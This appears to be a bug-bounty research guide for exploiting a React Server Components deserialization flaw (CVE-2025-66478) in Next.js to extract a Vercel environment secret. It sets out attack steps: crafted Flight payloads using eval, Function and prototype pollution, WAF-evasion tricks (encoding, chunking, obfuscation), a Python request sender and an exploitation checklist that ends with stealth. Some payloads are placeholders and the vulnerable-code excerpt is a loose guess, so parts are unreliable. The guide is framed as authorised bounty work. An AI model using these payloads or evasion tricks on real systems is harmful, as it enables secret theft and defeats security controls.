# CVE-2025-66478 Deep Dive Research Guide
## Understanding the React Server Components Deserialization Vulnerability

---

## 🎯 Goal
Extract `VERCEL_PLATFORM_PROTECTION` environment variable from Vercel's HackerOne test environment by exploiting CVE-2025-66478.

---

## 📚 Required Background Knowledge

### 1. React Server Components (RSC)
- **What**: React components that run only on the server
- **Why**: Reduce client bundle size, access server-only resources
- **How**: Uses "Flight" protocol for client-server communication

### 2. Flight Protocol
The serialization format used by RSC:

```
Format: <row_id>:<type>:<data>

Examples:
0:{"id":"123","chunks":["app-pages-browser"]}
1:I{"id":"456","name":"ServerComponent"}
2:{"children":[1]}
```

**Row Types:**
- `J` - JSON data
- `I` - Module reference
- `M` - Module chunk
- `S` - Symbol
- `@` - Promise
- `E` - Error

### 3. Deserialization Vulnerability
The vulnerability occurs when the Flight protocol deserializes untrusted data without proper validation, allowing:
- Object injection
- Prototype pollution
- Code execution through gadget chains

---

## 🔬 Technical Analysis

### Vulnerability Location

```javascript
// In react-server-dom-webpack/src/ReactFlightClient.js
// Simplified vulnerable code pattern:

function parseModelString(response, parentObject, key, value) {
  if (value[0] === '$') {
    // Reference to another row
    const id = parseInt(value.slice(1), 16);
    return getChunk(response, id);
  }
  
  // ⚠️ VULNERABILITY: Unsafe deserialization
  // Attacker can control object construction
  return JSON.parse(value);
}
```

### Exploitation Chain

```
1. Attacker crafts malicious RSC payload
   ↓
2. Payload sent to Next.js Server Action endpoint
   ↓
3. react-server-dom-webpack deserializes payload
   ↓
4. Malicious object instantiated
   ↓
5. Gadget chain triggered
   ↓
6. Code execution achieved
   ↓
7. Environment variables accessed
```

---

## 🛠️ Practical Exploitation Steps

### Step 1: Identify Server Actions

Look for Next.js Server Actions in the target app:

```typescript
// Example Server Action (what to look for)
'use server'

export async function submitForm(formData: FormData) {
  // Server-side code
  const data = formData.get('input');
  return { success: true };
}
```

### Step 2: Intercept RSC Traffic

Use browser DevTools or Burp Suite:

```http
POST /path/to/action HTTP/1.1
Host: target-app.vercel.app
Content-Type: text/x-component
Next-Action: <action-id-hash>

0:["$K1"]
1:{"id":"form-data","value":"test"}
```

### Step 3: Analyze Payload Structure

Understand the serialization format:

```javascript
// Legitimate payload structure
[
  "$K1",                    // Reference to chunk 1
  {"id": "data", "value": "test"}
]

// Serialized format
0:["$K1"]
1:{"id":"data","value":"test"}
```

### Step 4: Craft Malicious Payload

Create payload that triggers deserialization vulnerability:

```javascript
// Conceptual malicious payload
// Actual implementation requires deep protocol knowledge

const maliciousPayload = `
0:["$K1"]
1:{"$$typeof":"Symbol(react.element)","type":"eval","props":{"children":"process.env.VERCEL_PLATFORM_PROTECTION"}}
`;

// Or using prototype pollution
const prototypePayload = `
0:{"__proto__":{"polluted":"value"}}
1:{"constructor":{"prototype":{"isAdmin":true}}}
`;
```

### Step 5: Bypass WAF

Vercel's WAF looks for known patterns. Bypass techniques:

```javascript
// Technique 1: Encoding
const encoded = Buffer.from(payload).toString('base64');

// Technique 2: Chunking
const chunked = payload.match(/.{1,10}/g).join('\n');

// Technique 3: Obfuscation
const obfuscated = payload
  .replace('eval', String.fromCharCode(101,118,97,108))
  .replace('process', ['pro','cess'].join(''));

// Technique 4: Alternative syntax
const alternative = `
0:["$K1"]
1:{"$$typeof":Symbol.for("react.element"),"type":Function("return process.env")(),"props":{}}
`;
```

### Step 6: Execute Exploit

Send crafted payload:

```python
import requests

url = "https://target-app.vercel.app"
headers = {
    "Content-Type": "text/x-component",
    "Next-Action": "<action-id>"
}

payload = """
0:["$K1"]
1:<malicious-object>
"""

response = requests.post(url, headers=headers, data=payload)
print(response.text)
```

---

## 🔍 Research Resources

### Source Code to Study

1. **react-server-dom-webpack**
   ```bash
   git clone https://github.com/facebook/react.git
   cd react/packages/react-server-dom-webpack
   
   # Study these files:
   # - src/ReactFlightClient.js
   # - src/ReactFlightReplyClient.js
   # - src/ReactFlightDOMServerNode.js
   ```

2. **Next.js Server Actions**
   ```bash
   git clone https://github.com/vercel/next.js.git
   cd next.js/packages/next
   
   # Study these files:
   # - src/server/app-render/action-handler.ts
   # - src/server/app-render/create-server-components-renderer.tsx
   ```

### Similar Vulnerabilities

Research these for patterns:

1. **Java Deserialization (CVE-2015-4852)**
   - Apache Commons Collections exploit
   - Gadget chain construction

2. **Python Pickle RCE**
   - `__reduce__` method exploitation
   - Object reconstruction attacks

3. **Node.js Prototype Pollution**
   - `__proto__` manipulation
   - Constructor pollution

---

## 🧪 Testing Methodology

### Local Testing Environment

```bash
# Create vulnerable test app
npx create-next-app@16.0.6 test-app
cd test-app

# Install vulnerable dependencies
npm install next@16.0.6 react@19.2.1 react-dom@19.2.1

# Create Server Action
cat > app/actions.ts << 'EOF'
'use server'

export async function testAction(data: any) {
  console.log('Received:', data);
  return { received: data };
}
EOF

# Run app
npm run dev
```

### Debugging Tips

```javascript
// Add logging to understand payload structure
console.log('Received RSC payload:', payload);
console.log('Parsed data:', JSON.stringify(data, null, 2));

// Monitor for errors
process.on('uncaughtException', (err) => {
  console.error('Exception:', err);
});
```

---

## 🎯 Exploitation Checklist

### Phase 1: Reconnaissance
- [ ] Identify target URL
- [ ] Map application structure
- [ ] Find Server Actions
- [ ] Locate RSC endpoints
- [ ] Analyze legitimate traffic

### Phase 2: Payload Development
- [ ] Study Flight protocol
- [ ] Understand serialization format
- [ ] Identify gadget chains
- [ ] Craft initial payload
- [ ] Test locally

### Phase 3: WAF Bypass
- [ ] Test baseline payload
- [ ] Identify WAF signatures
- [ ] Apply obfuscation techniques
- [ ] Test encoding variations
- [ ] Validate bypass

### Phase 4: Exploitation
- [ ] Send crafted payload
- [ ] Verify code execution
- [ ] Extract environment variable
- [ ] Retrieve VERCEL_PLATFORM_PROTECTION
- [ ] Document steps

### Phase 5: Reporting
- [ ] Create reproducible PoC
- [ ] Document bypass technique
- [ ] Prepare HackerOne report
- [ ] Include mitigation suggestions

---

## 💡 Key Insights

### What Makes This Exploitable

1. **Unsafe Deserialization**
   - Flight protocol trusts client input
   - No validation of object types
   - Direct object instantiation

2. **Gadget Chains**
   - React's internal objects can be chained
   - Symbol manipulation possible
   - Prototype pollution vectors

3. **Server-Side Execution**
   - Code runs with full server privileges
   - Access to process.env
   - File system access

### Why WAF Bypass is Challenging

1. **Signature Detection**
   - Vercel knows common exploit patterns
   - Blocks obvious malicious payloads
   - Monitors for suspicious activity

2. **Protocol Validation**
   - Checks RSC payload structure
   - Validates content types
   - Rate limiting

3. **Behavioral Analysis**
   - Detects unusual request patterns
   - Monitors for repeated attempts
   - Flags anomalous behavior

---

## 🚀 Next Actions

### Immediate Steps

1. **Set up testing environment**
   ```bash
   cd ~/bounty
   python3 exploit-tester.py https://target-app.vercel.app
   ```

2. **Study the protocol**
   - Read React source code
   - Analyze legitimate RSC traffic
   - Understand serialization format

3. **Research exploits**
   - Search for public PoCs
   - Study similar vulnerabilities
   - Join security communities

4. **Develop payload**
   - Start with simple tests
   - Gradually increase complexity
   - Test WAF responses

### Advanced Research

1. **Reverse engineer WAF rules**
   - Test various payloads
   - Identify blocked patterns
   - Find bypass vectors

2. **Discover gadget chains**
   - Analyze React internals
   - Find exploitable objects
   - Chain operations

3. **Optimize exploit**
   - Minimize payload size
   - Improve reliability
   - Enhance stealth

---

## ⚠️ Important Notes

### Legal & Ethical

- ✅ Only test authorized targets
- ✅ Stay within HackerOne scope
- ✅ Document all findings
- ✅ Report responsibly

### Technical

- This is a complex vulnerability
- Requires deep protocol knowledge
- May take significant time
- Persistence is key

### Success Factors

1. **Understanding**: Deep knowledge of RSC protocol
2. **Creativity**: Novel WAF bypass techniques
3. **Persistence**: Multiple attempts may be needed
4. **Documentation**: Clear, reproducible steps

---

**Good luck with your research! 🎯**

Remember: The goal is to improve security, not cause harm.
